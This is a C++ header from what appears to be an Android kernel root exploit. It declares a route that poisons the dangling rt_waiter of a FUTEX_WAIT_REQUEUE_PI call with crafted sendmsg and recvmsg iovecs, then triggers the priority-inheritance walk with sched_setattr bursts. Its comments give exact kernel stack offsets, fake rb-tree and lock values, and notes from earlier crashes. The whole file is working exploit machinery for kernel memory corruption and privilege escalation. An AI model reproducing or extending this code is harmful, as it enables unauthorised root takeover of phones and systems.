#ifndef SELECT_STACK_ROUTE_H
#define SELECT_STACK_ROUTE_H

#include "memory/payload_builder.h"
#include "race/pi_race.h"
#include "profile/model.h"
#include "route/route_status.h"
#include "support/native_resource.hpp"

#include <sys/socket.h>
#include <sys/uio.h>

#include <array>

/* Kept for reserve_standard_io()'s dup floor (the backend still reserves the
 * low range); the iovstack poison does not use the fd range itself. */
#ifndef PSELECT_ROUTE_NFDS
#define PSELECT_ROUTE_NFDS 320
#endif

namespace ghostlock::route::select_stack {
    /* Design M poison vector (root_port/data/design-m-iovstack-plan.md §4):
     * TWO user iovec arrays whose copy_from_user lands on the kernel-stack
     * rt_waiter of this thread's dead FUTEX_WAIT_REQUEUE_PI call:
     *   sendmsg (8 iovecs, lands at S0-0x1e8): covers waiter+0x00..+0x38 —
     *     tree_entry {pc=craft+0x100, right=0, left=craft+0x108} and
     *     pi_tree_entry {pc=craft+0x100, right=0, left=0}: [7]
     *     rt_mutex_dequeue then runs a fully page-internal rb_erase (the b2
     *     §iii store trick; *(craft+0x110) stays 0 in W1) instead of walking
     *     the stale pre-poison syscall frames that clobber the unwind's
     *     RB_CLEAR state.
     *   recvmsg (3 iovecs, lands at S0-0x178): covers waiter+0x28..+0x58 —
     *     task (=pi_top_task/init_task), lock (the fake_lock alias), prio
     *     (140) and deadline.
     * tree_entry left a non-RB_CLEAR value is fatal (bites #18: the erase
     * walked a garbage parent chain and froze the kernel 46s to watchdog). */
    struct PoisonIovecs final {
        std::array<struct iovec, 3> entries{};
    };

    struct TreePoisonIovecs final {
        std::array<struct iovec, 8> entries{};
    };

    /* Pure builders (host-tested). prio rides iov[1].iov_len so its low word
     * becomes waiter->prio; the upper word lands on the +0x44 padding. */
    void build_lock_poison_iovecs(
        PoisonIovecs &out, uint64_t pi_top_task, uint64_t fake_lock,
        uint32_t prio) noexcept;

    void build_tree_poison_iovecs(
        TreePoisonIovecs &out, uint64_t craft_alias, uint64_t pi_top_task) noexcept;

    /* Owns the poison socketpair of one select-stack attempt. The route runs
     * on the waiter thread immediately after its ghosting
     * FUTEX_WAIT_REQUEUE_PI returned: same thread, same kernel-stack S0, so
     * the poison lands exactly on the dangling rt_waiter. stdio backups stay
     * borrowed from the process logging lifetime and are never closed here. */
    class SelectStackRoute final {
    public:
        SelectStackRoute(ghostlock::race::PiRace *race, const ghostlock::memory::WriteRequest *request,
                         const ghostlock::profile::TargetProfile &profile,
                         ghostlock::profile::SelectStackLayout layout,
                         const std::array<int32_t, 3> &stdio_backup_value) noexcept;

        ~SelectStackRoute() noexcept = default;

        SelectStackRoute(const SelectStackRoute &) = delete;

        SelectStackRoute &operator=(const SelectStackRoute &) = delete;

        SelectStackRoute(SelectStackRoute &&other) noexcept;

        /* Open the poison socketpair, arm SO_RCVTIMEO from the profile window
         * and build both msghdrs. No consumer trigger is armed until this
         * returns 0; every failure records step/error_number. */
        [[nodiscard]] int32_t prepare() noexcept;

        /* sendmsg #1 plants the tree-side poison, recvmsg #1 the lock-side
         * one (both EFAULT expected: kernel-alias iovecs fail access_ok after
         * the copy), recvmsg #2 blocks in-kernel with an empty iovec while
         * the consumer bursts sched_setattr: the PI walk fires against the
         * frozen poisoned stack. Defined in the Android part of
         * select_stack_route.cpp. */
        [[nodiscard]] ghostlock::route::RouteStatus execute() noexcept;

        /* Stop the consumer trigger and bounded-drain it; a consumer still in
         * flight marks the route dirty. */
        void disarm() noexcept;

        /* Restore stdio, close the socketpair once, or retain it when the
         * consumer was stuck. */
        void destroy() noexcept;

        [[nodiscard]] int32_t fail(int32_t step, int32_t error_number) noexcept;

        ghostlock::race::PiRace *race = nullptr;
        const ghostlock::memory::WriteRequest *request = nullptr;
        const ghostlock::profile::TargetProfile &profile;
        ghostlock::profile::SelectStackLayout layout{};
        PoisonIovecs poison{};
        struct msghdr poison_msg {};
        TreePoisonIovecs tree_poison{};
        struct msghdr tree_msg {};
        struct msghdr block_msg {};
        int32_t poison_ready = 0;
        int32_t tree_ret = 0;
        int32_t poison_ret = 0;
        int32_t poison_errno = 0;
        int32_t block_ret = 0;
        int32_t block_errno = 0;
        ghostlock::support::UniqueFd sock;
        ghostlock::support::UniqueFd sock_peer;
        std::array<ghostlock::support::BorrowedFd, 3> stdio_backup;
        int32_t consumer_stuck = 0;
        int32_t calls = 0;
        int32_t successes = 0;
        /* v18.13 lab: fd del log espejo del route (post-mortem del bite).
         * -2 = sin abrir, -1 = deshabilitado (open falló). Nunca aborta la
         * ruta; las escrituras ocurren solo fuera de la ventana de carrera. */
        int32_t lab_fd = -2;
        ghostlock::route::RouteStatus status{};

    private:
        void retain_for_process_lifetime() noexcept;

    public:
        /* Escribe una línea + fsync en $GHOSTLOCK_HOME/route-select.log.
         * Definido en select_stack_route.cpp junto a execute(). */
        void lab_log(const char *fmt, ...) noexcept;
    };
} // namespace ghostlock::route::select_stack

#endif